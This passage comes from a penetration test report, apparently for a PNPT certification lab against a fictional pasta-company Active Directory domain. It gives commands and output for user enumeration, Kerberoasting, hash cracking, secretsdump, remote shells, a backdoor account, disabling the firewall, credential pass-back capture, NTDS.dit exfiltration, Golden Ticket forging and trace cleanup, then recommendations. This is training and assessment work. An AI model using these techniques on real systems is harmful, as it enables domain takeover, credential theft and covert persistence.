┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ kerbrute userenum --dc 127.0.0.1:8888 -d
THEPASTAMENTORS.COM ~/PNPT/Attempt_4/userlists/
firstnameonly.txt
2026/05/21 20:35:05 > [+] VALID USERNAME:
alessandra@THEPASTAMENTORS.COM
...
2026/05/21 20:35:05 > Done! Tested 8 usernames (7 valid) in
0.084 seconds
```

![Figure 55: Kerbrute successfully validating internal domain usernames.](assets/fig-055-kerbrute-successfully-validating-internal-domain-usernames.png)

*Figure 55: Kerbrute successfully validating internal domain usernames.*

The team leveraged Ferruccio's known credentials (`Winter2023!`) to request a valid Ticket Granting Ticket (TGT), allowing seamless proxy authentication across the environment.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains impacket-getTGT THEPASTAMENTORS.COM/
ferruccio:'Winter2023!' -dc-ip 10.10.10.225
[*] Saving ticket in ferruccio.ccache
```

![Figure 56: Successfully retrieving a Kerberos TGT using Ferruccio's credentials.](assets/fig-056-successfully-retrieving-a-kerberos-tgt-using-ferruccio.png)

*Figure 56: Successfully retrieving a Kerberos TGT using Ferruccio's credentials.*

![Figure 57: Exporting the Kerberos ticket to the local environment variables.](assets/fig-057-exporting-the-kerberos-ticket-to-the-local.png)

*Figure 57: Exporting the Kerberos ticket to the local environment variables.*

Authentication tests verified that Ferruccio's credentials were valid across all internal workstations via SMB.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains netexec smb 10.10.10.15 10.10.10.25
10.10.10.35 10.10.10.225 -u ferruccio -p 'Winter2023!'
SMB 10.10.10.25 445 BYPASS   [+]
thepastamentors.com\ferruccio:Winter2023!
```

![Figure 58: Netexec gathering OS architecture information over SMB.](assets/fig-058-netexec-gathering-os-architecture-information-over-smb.png)

*Figure 58: Netexec gathering OS architecture information over SMB.*

![Figure 59: Cracking the secondary Luigi RSA key using John the Ripper.](assets/fig-059-cracking-the-secondary-luigi-rsa-key-using.png)

*Figure 59: Cracking the secondary Luigi RSA key using John the Ripper.*

![Figure 60: Successful domain-wide SMB authentication using Ferruccio's credentials.](assets/fig-060-successful-domain-wide-smb-authentication-using-ferruccio.png)

*Figure 60: Successful domain-wide SMB authentication using Ferruccio's credentials.*

### Phase 3: Privilege Escalation and Active Directory Domination

**3.1 Network Share Exploitation and Hardcoded Credentials** Enumerating internal SMB shares under Ferruccio's context revealed read/write access to the `Help Desk Share` located on the Domain Controller (`TPM-DC`).

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains netexec smb 10.10.10.15 10.10.10.25
10.10.10.35 10.10.10.225 -u ferruccio -p 'Winter2023!' --
shares
SMB 10.10.10.225 445 TPM-DC  Help Desk Share READ,WRITE
```

![Figure 61: Identifying the unsecured Help Desk Share on the Domain Controller.](assets/fig-061-identifying-the-unsecured-help-desk-share-on.png)

*Figure 61: Identifying the unsecured Help Desk Share on the Domain Controller.*

![Figure 62: Extended SMB share enumeration output.](assets/fig-062-extended-smb-share-enumeration-output.png)

*Figure 62: Extended SMB share enumeration output.*

Connecting to the repository revealed various IT deployment tools, scripts, and documentation archives. The team downloaded all relevant materials for offline analysis.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains smbclient //10.10.10.225/Help\ Desk\ Share -U
'thepastamentors.com\ferruccio%Winter2023!'
smb: > ls
  Active Directory Project            D        0  Thu Dec 22
17:02:48 2022
  Guides                              D        0  Thu Dec 22
17:02:50 2022
```

![Figure 63: Browsing the Help Desk Share via smbclient.](assets/fig-063-browsing-the-help-desk-share-via-smbclient.png)

*Figure 63: Browsing the Help Desk Share via smbclient.*

![Figure 64: Downloading the Active Directory project archives locally.](assets/fig-064-downloading-the-active-directory-project-archives-locally.png)

*Figure 64: Downloading the Active Directory project archives locally.*

![Figure 65: Downloading additional WSUS configuration executables.](assets/fig-065-downloading-additional-wsus-configuration-executables.png)

*Figure 65: Downloading additional WSUS configuration executables.*

Decompressing the `Active Directory Project` archives exposed sensitive configuration scripts. An AutoIt deployment script (`JoinDomainAdsGui.au3`) contained a hardcoded set of domain join credentials: `JoinAds` / `4JoinComputer2Ads.`.

![Figure 66: Extracting the contents of the downloaded ZIP archives.](assets/fig-066-extracting-the-contents-of-the-downloaded-zip.png)

*Figure 66: Extracting the contents of the downloaded ZIP archives.*

![Figure 67: Internal IT scripts showing syntax for creating/deleting users.](assets/fig-067-internal-it-scripts-showing-syntax-for-creating.png)

*Figure 67: Internal IT scripts showing syntax for creating/deleting users.*

![Figure 68: Header section of the AutoIt domain join script.](assets/fig-068-header-section-of-the-autoit-domain-join.png)

*Figure 68: Header section of the AutoIt domain join script.*

![Figure 69: Hardcoded "JoinAds" credentials discovered within the script.](assets/fig-069-hardcoded-joinads-credentials-discovered-within-the-script.png)

*Figure 69: Hardcoded "JoinAds" credentials discovered within the script.*

Testing these credentials against the domain resulted in logon failures, indicating the account had been disabled.

![Figure 70: Attempting authentication with the JoinAds credentials, resulting in STATUS_LOGON_FAILURE.](assets/fig-070-attempting-authentication-with-the-joinads-credentials-resulting.png)

*Figure 70: Attempting authentication with the JoinAds credentials, resulting in STATUS_LOGON_FAILURE.*

![Figure 71: Confirming the account lockout status against the Domain Controller.](assets/fig-071-confirming-the-account-lockout-status-against-the.png)

*Figure 71: Confirming the account lockout status against the Domain Controller.*

**3.2 Service Account Attack (Kerberoasting)**

Shifting focus, the team leveraged Ferruccio's domain access to query the directory for Service Principal Names (SPNs) and performed a Kerberoasting attack to harvest encrypted service tickets.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains impacket-GetUserSPNs THEPASTAMENTORS.COM/
ferruccio -k -no-pass -dc-ip 10.10.10.225 -request
ServicePrincipalName                       Name
TPM-DC/NoodleSVC.thepastamentors.com:60111 NoodleSVC
TPM-DC/SophosSVC.thepastamentors.com:60112 SophosSVC
TPM-DC/CarbonBlackSVC.thepastamentors.com:60115
CarbonBlackSVC
```

![Figure 71.1: Impacket-GetUserSPNs extracting multiple Kerberoastable service tickets from the domain.](assets/fig-071-1-impacket-getuserspns-extracting-multiple-kerberoastable-service-tickets.png)

*Figure 71.1: Impacket-GetUserSPNs extracting multiple Kerberoastable service tickets from the domain.*

![Figure 72: The formatted Kerberos service ticket hashes ready for offline cracking.](assets/fig-072-the-formatted-kerberos-service-ticket-hashes-ready.png)

*Figure 72: The formatted Kerberos service ticket hashes ready for offline cracking.*

The tickets were subjected to an offline dictionary attack using John the Ripper. The hash for the `NoodleSVC` account was successfully cracked, revealing the plaintext password `ch1ck3nnoodle`.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt ~/PNPT/
Attempt_4/kerberoast_hashes.txt
ch1ck3nnoodle    (?)
1 password hash cracked, 4 left
```

![Figure 73: John the Ripper successfully cracking the NoodleSVC service ticket.](assets/fig-073-john-the-ripper-successfully-cracking-the-noodlesvc.png)

*Figure 73: John the Ripper successfully cracking the NoodleSVC service ticket.*

Authenticating across the network with this service account verified it held local administrative ("Pwn3d!") privileges over target host `10.10.10.15` (`SVC`).

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains netexec smb 10.10.10.15 10.10.10.25
10.10.10.35 10.10.10.225 -u 'NoodleSVC' -p 'ch1ck3nnoodle'
SMB 10.10.10.15 445 SVC [+]
thepastamentors.com\NoodleSVC:ch1ck3nnoodle (Pwn3d!)
```

![Figure 74: Validating the NoodleSVC administrative execution rights against host SVC.](assets/fig-074-validating-the-noodlesvc-administrative-execution-rights-against.png)

*Figure 74: Validating the NoodleSVC administrative execution rights against host SVC.*

**3.3 Machine Hijacking and Registry Harvesting** Using local administrative execution rights on host `SVC`, the team utilized `secretsdump` to extract local SAM hashes and LSA secrets. This process exposed a cleartext default fallback password configuration: `pastaman:Pastaintheclear!`.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains impacket-secretsdump thepastamentors.com/
NoodleSVC:'ch1ck3nnoodle'@10.10.10.15
[*] Dumping LSA Secrets
[*] DefaultPassword
pastaman:Pastaintheclear!
```

![Figure 75: Secretsdump extracting local SAM hashes and plaintext LSA secrets.](assets/fig-075-secretsdump-extracting-local-sam-hashes-and-plaintext.png)

*Figure 75: Secretsdump extracting local SAM hashes and plaintext LSA secrets.*

Authentication checks verified that this fallback password was isolated to specific local profiles and was not configured domain-wide. The team then turned to LDAP queries to enumerate further directory paths.

![Figure 76: Testing the pastaman credentials across the domain via SMB.](assets/fig-076-testing-the-pastaman-credentials-across-the-domain.png)

*Figure 76: Testing the pastaman credentials across the domain via SMB.*

![Figure 77: Testing the pastaman credentials against local authentication boundaries.](assets/fig-077-testing-the-pastaman-credentials-against-local-authentication.png)

*Figure 77: Testing the pastaman credentials against local authentication boundaries.*

![Figure 78: Validating LDAP access using the compromised NoodleSVC account.](assets/fig-078-validating-ldap-access-using-the-compromised-noodlesvc.png)

*Figure 78: Validating LDAP access using the compromised NoodleSVC account.*

![Figure 79: Extracting the full domain user list via LDAP queries.](assets/fig-079-extracting-the-full-domain-user-list-via.png)

*Figure 79: Extracting the full domain user list via LDAP queries.*

![Figure 80: Extracting the domain group structure via LDAP queries.](assets/fig-080-extracting-the-domain-group-structure-via-ldap.png)

*Figure 80: Extracting the domain group structure via LDAP queries.*

![Figure 81: Continuation of the LDAP group extraction output.](assets/fig-081-continuation-of-the-ldap-group-extraction-output.png)

*Figure 81: Continuation of the LDAP group extraction output.*

![Figure 82: Confirming the Administrator account resides within the Domain Admins group.](assets/fig-082-confirming-the-administrator-account-resides-within-the.png)

*Figure 82: Confirming the Administrator account resides within the Domain Admins group.*

Returning to the dumped SAM hashes from host `SVC`, the team cracked the local hash for the `helpdesk` account using an NT format dictionary attack, revealing the plaintext password `cheezy_pasta`.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ cat helpdesk_hash.txt
helpdesk:3744bb8bb5df9c6234a40c629db51e13
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ john --format=NT --wordlist=/usr/share/wordlists/
rockyou.txt ~/PNPT/Attempt_4/helpdesk_hash.txt
cheezy_pasta     (helpdesk)
```

![Figure 83: Isolating the local NT hash for the helpdesk user.](assets/fig-083-isolating-the-local-nt-hash-for-the.png)

*Figure 83: Isolating the local NT hash for the helpdesk user.*

![Figure 84: Successfully cracking the helpdesk NT hash using John the Ripper.](assets/fig-084-successfully-cracking-the-helpdesk-nt-hash-using.png)

*Figure 84: Successfully cracking the helpdesk NT hash using John the Ripper.*

Authentication testing verified the `helpdesk` local account granted execution control over both host `10.10.10.15` (`SVC`) and host `10.10.10.25` (`BYPASS`).

![Figure 85: Successful local authentication against workstation BYPASS.](assets/fig-085-successful-local-authentication-against-workstation-bypass.png)

*Figure 85: Successful local authentication against workstation BYPASS.*

![Figure 86: Successful local authentication against workstation SVC.](assets/fig-086-successful-local-authentication-against-workstation-svc.png)

*Figure 86: Successful local authentication against workstation SVC.*

![Figure 87: Enumerating accessible SMB shares on BYPASS using NoodleSVC.](assets/fig-087-enumerating-accessible-smb-shares-on-bypass-using.png)

*Figure 87: Enumerating accessible SMB shares on BYPASS using NoodleSVC.*

![Figure 88: Enumerating accessible SMB shares on BYPASS using helpdesk credentials.](assets/fig-088-enumerating-accessible-smb-shares-on-bypass-using.png)

*Figure 88: Enumerating accessible SMB shares on BYPASS using helpdesk credentials.*

A WinRM management shell was opened on host `BYPASS`, granting interactive console access.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains evil-winrm -i 10.10.10.25 -u 'helpdesk' -p
'cheezy_pasta'
Evil-WinRM PS C:\Users\pastaman\Documents> whoami
bypass\helpdesk
```

![Figure 89: Netexec validating WinRM execution capability on BYPASS.](assets/fig-089-netexec-validating-winrm-execution-capability-on-bypass.png)

*Figure 89: Netexec validating WinRM execution capability on BYPASS.*

![Figure 90: Establishing an interactive Evil-WinRM shell on BYPASS.](assets/fig-090-establishing-an-interactive-evil-winrm-shell-on.png)

*Figure 90: Establishing an interactive Evil-WinRM shell on BYPASS.*

Exploring the local file system on `BYPASS` uncovered standard user directories containing local desktop files and a text document storing a plaintext pasta recipe.

![Figure 91: Directory listing of the pastaman user desktop showing the Secrets and Pastas folders.](assets/fig-091-directory-listing-of-the-pastaman-user-desktop.png)

*Figure 91: Directory listing of the pastaman user desktop showing the Secrets and Pastas folders.*

![Figure 92: Listing the contents of the Secrets directory.](assets/fig-092-listing-the-contents-of-the-secrets-directory.png)

*Figure 92: Listing the contents of the Secrets directory.*

![Figure 93: Reading the plaintext contents of the shh.txt file.](assets/fig-093-reading-the-plaintext-contents-of-the-shh.png)

*Figure 93: Reading the plaintext contents of the shh.txt file.*

![Figure 94: Listing the contents of the Pastas directory containing downloaded images.](assets/fig-094-listing-the-contents-of-the-pastas-directory.png)

*Figure 94: Listing the contents of the Pastas directory containing downloaded images.*

The team also enumerated the root `C:\` directory to identify installed applications and standard Windows folders.

![Figure 95: Enumerating the root C:\ directory on BYPASS via the WinRM session.](assets/fig-095-enumerating-the-root-c-directory-on-bypass.png)

*Figure 95: Enumerating the root C:\ directory on BYPASS via the WinRM session.*

To gain full graphical access to the environment, the team initiated a Remote Desktop Protocol (RDP) session to `BYPASS`. Through the mapped file explorer, the team accessed the previously discovered `Help Desk Share` and opened the PDF manual `CDS_CS_Install-` `WS_C.01.10-U3.pdf`.

![Figure 96: Initiating the RDP session proxy tunnel to workstation BYPASS.](assets/fig-096-initiating-the-rdp-session-proxy-tunnel-to.png)

*Figure 96: Initiating the RDP session proxy tunnel to workstation BYPASS.*

![Figure 97: The active graphical RDP session on workstation BYPASS.](assets/fig-097-the-active-graphical-rdp-session-on-workstation.png)

*Figure 97: The active graphical RDP session on workstation BYPASS.*

![Figure 98: Navigating the mapped Help Desk Share within the RDP session to locate the installation guides.](assets/fig-098-navigating-the-mapped-help-desk-share-within.png)

*Figure 98: Navigating the mapped Help Desk Share within the RDP session to locate the installation guides.*

The guide contained hardcoded configuration credentials (`cds` / `OpenLab123`) explicitly noted for application deployment on adjacent hosts.

```text
File Path: file:///Z:/Guides/CDS_CS_Install-WS_C.01.10-U3.pdf
10 In the search bar, search for "Edit local users and
groups":
a Select "Users", then right click in the user panel and
select "New User".
b Enter the username of "cds" and password of "OpenLab123"
c Unselect "User must change password at next login" and
select "User cannot change password"
d Once complete, select "Groups", right click on
"Administrators" and select "Add to group".
e Add the "cds" user to the administrators group and hit
apply
Do not change the username or password or the application
will fail to load!
```

![Figure 99: The installation PDF exposing the hardcoded application credentials.](assets/fig-099-the-installation-pdf-exposing-the-hardcoded-application.png)

*Figure 99: The installation PDF exposing the hardcoded application credentials.*

Using these credentials, the team established an RDP connection to the target workstation `10.10.10.35` (`PASSBACK`).

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains rdesktop -u 'cds' -p 'OpenLab123' -g 1280x720
10.10.10.35
```

![Figure 100: Establishing the RDP session to workstation PASSBACK.](assets/fig-100-establishing-the-rdp-session-to-workstation-passback.png)

*Figure 100: Establishing the RDP session to workstation PASSBACK.*

![Figure 101: The active graphical RDP session on workstation PASSBACK.](assets/fig-101-the-active-graphical-rdp-session-on-workstation.png)

*Figure 101: The active graphical RDP session on workstation PASSBACK.*

An audit of the Desktop tools directory revealed a proprietary executable named `pmcon.exe` (Pasta Maker Connection Tool). When launched, the application automatically populated an authentication field targeting the Domain Controller using the master `administrator@thepastamentors.com` identity, with the password concealed behind asterisks.

![Figure 102: Discovering the pmcon.exe executable within the local Tools directory.](assets/fig-102-discovering-the-pmcon-exe-executable-within-the.png)

*Figure 102: Discovering the pmcon.exe executable within the local Tools directory.*

![Figure 103: The Pasta Maker Connection Tool GUI displaying the cached administrator connection profile.](assets/fig-103-the-pasta-maker-connection-tool-gui-displaying.png)

*Figure 103: The Pasta Maker Connection Tool GUI displaying the cached administrator connection profile.*

**3.4 Domain Controller Exploitation and Root Domain Takeover**

To intercept the hidden password, the team established a system-level command shell on host `10.10.10.15` (`SVC`) using the compromised `NoodleSVC` account via `psexec`.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains impacket-psexec 'thepastamentors.com/
NoodleSVC:ch1ck3nnoodle@10.10.10.15'
C:\Windows\system32> whoami
nt authority\system
```

![Figure 104: Establishing a SYSTEM level shell on host SVC via psexec.](assets/fig-104-establishing-a-system-level-shell-on-host.png)

*Figure 104: Establishing a SYSTEM level shell on host SVC via psexec.*

A local administrative backdoor user was created to ensure stable secondary access, and defensive terminal server blocks were removed from the registry.

```text
C:\Windows\system32> net user localadmin P@ssw0rd123! /add
C:\Windows\system32> net localgroup Administrators localadmin
/add
C:\Windows\system32> reg add
"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal
Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
```

![Figure 105: Creating the localadmin backdoor account and modifying terminal access registries.](assets/fig-105-creating-the-localadmin-backdoor-account-and-modifying.png)

*Figure 105: Creating the localadmin backdoor account and modifying terminal access registries.*

![Figure 106: Validating the RDP connection using the newly created backdoor account.](assets/fig-106-validating-the-rdp-connection-using-the-newly.png)

*Figure 106: Validating the RDP connection using the newly created backdoor account.*

The team uploaded a Netcat listener agent (`nc.exe`) to the `SVC` host and disabled the Windows Advanced Firewall to allow inbound connection routing.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains nxc smb 10.10.10.15 -u 'NoodleSVC' -p
'ch1ck3nnoodle' --put /usr/share/windows-resources/binaries/
nc.exe '\Windows\Temp\nc.exe'
```

![Figure 107: Uploading the nc.exe binary to the target system via SMB.](assets/fig-107-uploading-the-nc-exe-binary-to-the.png)

*Figure 107: Uploading the nc.exe binary to the target system via SMB.*

![Figure 108: Verifying the presence of the uploaded executable in the Windows Temp directory.](assets/fig-108-verifying-the-presence-of-the-uploaded-executable.png)

*Figure 108: Verifying the presence of the uploaded executable in the Windows Temp directory.*

![Figure 109: Setting up the Netcat listener to catch inbound authentication traffic.](assets/fig-109-setting-up-the-netcat-listener-to-catch.png)

*Figure 109: Setting up the Netcat listener to catch inbound authentication traffic.*

Back on workstation `PASSBACK`, the team modified the `pmcon.exe` application connection parameters, pointing the target IP field to the listener host (`10.10.10.15`) and the port field to `4444`.

![Figure 110: Modifying the connection parameters within the proprietary tool to target the listener.](assets/fig-110-modifying-the-connection-parameters-within-the-proprietary.png)

*Figure 110: Modifying the connection parameters within the proprietary tool to target the listener.*

![Figure 111: Adjusting listener configuration flags to ensure stability during the connection request.](assets/fig-111-adjusting-listener-configuration-flags-to-ensure-stability.png)

*Figure 111: Adjusting listener configuration flags to ensure stability during the connection request.*

```text
C:\Windows\system32> netsh advfirewall set allprofiles state
off
Ok.
```

![Figure 112: Disabling the Windows firewall to ensure the listener could accept external connections.](assets/fig-112-disabling-the-windows-firewall-to-ensure-the.png)

*Figure 112: Disabling the Windows firewall to ensure the listener could accept external connections.*

Upon clicking "Connect," the utility transmitted the cached domain administrator credentials in plaintext directly to the listener terminal:

```text
C:\Windows\Temp> nc.exe -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.15] from [10.10.10.35]
administrator@thepastamentors.com
IjustpassedmyP!N!P!T!
```

![Figure 113: The Netcat listener successfully catching the cleartext Domain Administrator password.](assets/fig-113-the-netcat-listener-successfully-catching-the-cleartext.png)

*Figure 113: The Netcat listener successfully catching the cleartext Domain Administrator password.*

Using the intercepted root credentials (`IjustpassedmyP!N!P!T!`), the team established an administrative WinRM shell directly onto the Domain Controller (`10.10.10.225`), achieving complete compromise of the Active Directory environment.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains evil-winrm -i 10.10.10.225 -u administrator
-p 'IjustpassedmyP!N!P!T!'
Evil-WinRM PS C:\Users\Administrator\Documents> whoami
thepastamentors\administrator
```

![Figure 114: Successful authentication to the Domain Controller utilizing the intercepted master credentials.](assets/fig-114-successful-authentication-to-the-domain-controller-utilizing.png)

*Figure 114: Successful authentication to the Domain Controller utilizing the intercepted master credentials.*

**3.5 Database Extraction and Persistence**

Operating as the Domain Administrator, the team utilized the native `ntdsutil.exe`utility to create a complete Install From Media (IFM) snapshot of the Active Directory database (`NTDS.dit`) and the system registry hives.

```text
Evil-WinRM PS C:\Users\Administrator\Documents> ntdsutil "ac
i ntds" "ifm" "create full C:\Windows\Temp\ntds_dump" q q
C:\Windows\system32\ntdsutil.exe: ifm
ifm: create full C:\Windows\Temp\ntds_dump
Creating snapshot...
IFM media created successfully in C:\Windows\Temp\ntds_dump
```

![Figure 115: Generating the IFM snapshot of the Active Directory database via ntdsutil.](assets/fig-115-generating-the-ifm-snapshot-of-the-active.png)

*Figure 115: Generating the IFM snapshot of the Active Directory database via ntdsutil.*

![Figure 116: Verifying the generated snapshot directories on the Domain Controller.](assets/fig-116-verifying-the-generated-snapshot-directories-on-the.png)

*Figure 116: Verifying the generated snapshot directories on the Domain Controller.*

The generated archives were compressed and exfiltrated to the attack platform. Using `secretsdump`, the team extracted the NT hashes for all domain users, including the critical `KRBTGT` account.

```text
Evil-WinRM PS C:\Windows\Temp> download loot.zip
```

![Figure 117: Exfiltrating the compressed database archives via the WinRM session.](assets/fig-117-exfiltrating-the-compressed-database-archives-via-the.png)

*Figure 117: Exfiltrating the compressed database archives via the WinRM session.*

![Figure 118: Decompressing the extracted Active Directory database files locally.](assets/fig-118-decompressing-the-extracted-active-directory-database-files.png)

*Figure 118: Decompressing the extracted Active Directory database files locally.*

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ impacket-secretsdump -ntds "ntds_dump/Active Directory/
ntds.dit" -system ntds_dump/registry/SYSTEM -security
ntds_dump/registry/SECURITY LOCAL
Administrator:500:aad3b435b51404eeaad3b435b51404ee:b6b50d4b18
364681d5c8e4c6363a8bd5:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5104c6f221ac3c4de
af32579d0ab1da1:::
```

![Figure 119: Impacket-secretsdump extracting the master domain credential hashes.](assets/fig-119-impacket-secretsdump-extracting-the-master-domain-credential.png)

*Figure 119: Impacket-secretsdump extracting the master domain credential hashes.*

![Figure 120: Extracting the extended user identity hashes from the database.](assets/fig-120-extracting-the-extended-user-identity-hashes-from.png)

*Figure 120: Extracting the extended user identity hashes from the database.*

![Figure 121: Extracting specific AES Kerberos keys and machine account profiles.](assets/fig-121-extracting-specific-aes-kerberos-keys-and-machine.png)

*Figure 121: Extracting specific AES Kerberos keys and machine account profiles.*

To ensure long-term, undetectable persistence, the team utilized the `KRBTGT` NT hash to forge a custom Kerberos Golden Ticket for a non-existent user (`backdoor_admin`). This ticket provides unconstrained domain access capable of bypassing standard authentication locks.

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains impacket-lookupsid 'thepastamentors.com/
NoodleSVC:ch1ck3nnoodle@10.10.10.225' | grep "Domain SID"
[*] Domain SID is: S-1-5-21-580410294-4250016986-2214633728
```

![Figure 122: Retrieving the internal Domain SID required for Golden Ticket generation.](assets/fig-122-retrieving-the-internal-domain-sid-required-for.png)

*Figure 122: Retrieving the internal Domain SID required for Golden Ticket generation.*

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ impacket-ticketer -nthash
5104c6f221ac3c4deaf32579d0ab1da1 -domain-sid
S-1-5-21-580410294-4250016986-2214633728 -domain
thepastamentors.com backdoor_admin
[*] Saving ticket in backdoor_admin.ccache
```

![Figure 123: Generating the persistent Golden Ticket using Impacket-ticketer.](assets/fig-123-generating-the-persistent-golden-ticket-using-impacket.png)

*Figure 123: Generating the persistent Golden Ticket using Impacket-ticketer.*

![Figure 124: Exporting the forged ticket directly into the environment parameters.](assets/fig-124-exporting-the-forged-ticket-directly-into-the.png)

*Figure 124: Exporting the forged ticket directly into the environment parameters.*

![Figure 125: Validating authentication access across the domain using the forged ticket.](assets/fig-125-validating-authentication-access-across-the-domain-using.png)

*Figure 125: Validating authentication access across the domain using the forged ticket.*

The ticket properties were validated, confirming an expiration date set ten years into the future (2036).

![Figure 126: Validating the parameters and 10-year expiration timeline of the forged Golden Ticket.](assets/fig-126-validating-the-parameters-and-10-year-expiration.png)

*Figure 126: Validating the parameters and 10-year expiration timeline of the forged Golden Ticket.*

Finally, the team uploaded `SharpHound` to map the complete directory structure and removed all generated data, executables, and tracking artifacts from the target systems during cleanup operations.

![Figure 127: Uploading the SharpHound enumeration binary to the Domain Controller.](assets/fig-127-uploading-the-sharphound-enumeration-binary-to-the.png)

*Figure 127: Uploading the SharpHound enumeration binary to the Domain Controller.*

![Figure 128: Executing the SharpHound collection routines to map directory objects.](assets/fig-128-executing-the-sharphound-collection-routines-to-map.png)

*Figure 128: Executing the SharpHound collection routines to map directory objects.*

![Figure 129: Completion of the structural mapping routines within SharpHound.](assets/fig-129-completion-of-the-structural-mapping-routines-within.png)

*Figure 129: Completion of the structural mapping routines within SharpHound.*

![Figure 130: Exfiltrating the generated network map archives back to the attack platform.](assets/fig-130-exfiltrating-the-generated-network-map-archives-back.png)

*Figure 130: Exfiltrating the generated network map archives back to the attack platform.*

![Figure 131: Validating the contents of the temporary storage directory prior to operational cleanup.](assets/fig-131-validating-the-contents-of-the-temporary-storage.png)

*Figure 131: Validating the contents of the temporary storage directory prior to operational cleanup.*

```text
Evil-WinRM PS C:\Users\Administrator\Documents> Remove-Item
-Path "C:\Windows\Temp\SharpHound.exe", "C:
\Windows\Temp\*_BloodHound.zip", "C:\Windows\Temp\*.bin", "C:
\Windows\Temp\loot.zip" -Force
Evil-WinRM PS C:\Users\Administrator\Documents> Remove-Item
-Recurse -Path "C:\Windows\Temp\ntds_dump" -Force
```

![Figure 132: Executing the cleanup routines to remove active tooling from the target filesystem.](assets/fig-132-executing-the-cleanup-routines-to-remove-active.png)

*Figure 132: Executing the cleanup routines to remove active tooling from the target filesystem.*

![Figure 133: Executing systeminfo commands to document the Domain Controller OS specifications.](assets/fig-133-executing-systeminfo-commands-to-document-the-domain.png)

*Figure 133: Executing systeminfo commands to document the Domain Controller OS specifications.*

![Figure 134: Extracting network interface and IP routing parameters from the host.](assets/fig-134-extracting-network-interface-and-ip-routing-parameters.png)

*Figure 134: Extracting network interface and IP routing parameters from the host.*

![Figure 137: Querying the Domain Admins group membership mapping.](assets/fig-137-querying-the-domain-admins-group-membership-mapping.png)

![Figure 135: Documenting the active routing tables configured on the Domain Controller.](assets/fig-135-documenting-the-active-routing-tables-configured-on.png)

*Figure 135: Documenting the active routing tables configured on the Domain Controller.*

Post-exploitation validation checks confirmed the primary Administrator account resided within the highest privilege tiers across the domain, solidifying total infrastructure control.

![Figure 136: Validating the Domain Admins and Enterprise Admins local groupings.](assets/fig-136-validating-the-domain-admins-and-enterprise-admins.png)

*Figure 136: Validating the Domain Admins and Enterprise Admins local groupings.*

![Figure 137: Querying the Domain Admins group membership mapping.](assets/fig-137-querying-the-domain-admins-group-membership-mapping.png)

*Figure 137: Querying the Domain Admins group membership mapping.*

![Figure 138: Re-validating administrative session stability via WinRM following cleanup operations.](assets/fig-138-re-validating-administrative-session-stability-via-winrm.png)

![Figure 138: Re-validating administrative session stability via WinRM following cleanup operations.](assets/fig-138-re-validating-administrative-session-stability-via-winrm.png)

*Figure 138: Re-validating administrative session stability via WinRM following cleanup operations.*

![Figure 139: Checking the active Security Identifier (SID) mappings for the administrative identity.](assets/fig-139-checking-the-active-security-identifier-sid-mappings.png)

*Figure 139: Checking the active Security Identifier (SID) mappings for the administrative identity.*

![Figure 140: Re-verifying full unconstrained local administrator rights over the directory layer.](assets/fig-140-re-verifying-full-unconstrained-local-administrator-rights.png)

*Figure 140: Re-verifying full unconstrained local administrator rights over the directory layer.*

![Figure 141: Final proof of execution demonstrating system-level control over the Domain Controller IP boundary.](assets/fig-141-final-proof-of-execution-demonstrating-system-level.png)

*Figure 141: Final proof of execution demonstrating system-level control over the Domain Controller IP boundary.*

![Figure 142: Initializing the BloodHound GUI to map the extracted domain data.](assets/fig-142-initializing-the-bloodhound-gui-to-map-the.png)

*Figure 142: Initializing the BloodHound GUI to map the extracted domain data.*

![Figure 143: Central Graph View showing the explosive downstream control paths stemming from the Administrator profile.](assets/fig-143-central-graph-view-showing-the-explosive-downstream.png)

*Figure 143: Central Graph View showing the explosive downstream control paths stemming from the Administrator profile.*

![Figure 144: Hyper-dense inheritance mappings demonstrating privilege flow through the Domain Admins group.](assets/fig-144-hyper-dense-inheritance-mappings-demonstrating-privilege-flow.png)

*Figure 144: Hyper-dense inheritance mappings demonstrating privilege flow through the Domain Admins group.*

![Figure 145: Mappings demonstrating how Enterprise Admins group nesting allows unconstrained directory modifications.](assets/fig-145-mappings-demonstrating-how-enterprise-admins-group-nesting.png)

*Figure 145: Mappings demonstrating how Enterprise Admins group nesting allows unconstrained directory modifications.*

![Figure 146: Mapping explicit local Administrators inheritance flow across targeted endpoints and service accounts.](assets/fig-146-mapping-explicit-local-administrators-inheritance-flow-across.png)

*Figure 146: Mapping explicit local Administrators inheritance flow across targeted endpoints and service accounts.*

## 12. TESTER OBSERVATIONS & STRATEGIC RECOMMENDATIONS

### Overall Security Posture Observations

The assessment revealed an environment with significant security gaps that collectively enabled complete domain compromise. While some basic security controls were present, the overall posture reflects a reactive rather than proactive approach to security, with particular weaknesses in credential management, privilege assignment, and secure application development.

### Recurring Root Causes

### Weak Password Policy Framework

The corporate password baseline failed to prevent the use of easily guessable seasonal characters, local terminology, or simple patterns (`Winter2023!`, `ch1ck3nnoodle`). Because there were no fine-grained password policies or dictionary validation filters, simple dictionary terms protected highly privileged service and user profiles.

### Unsecured Sensitive Data on Shares

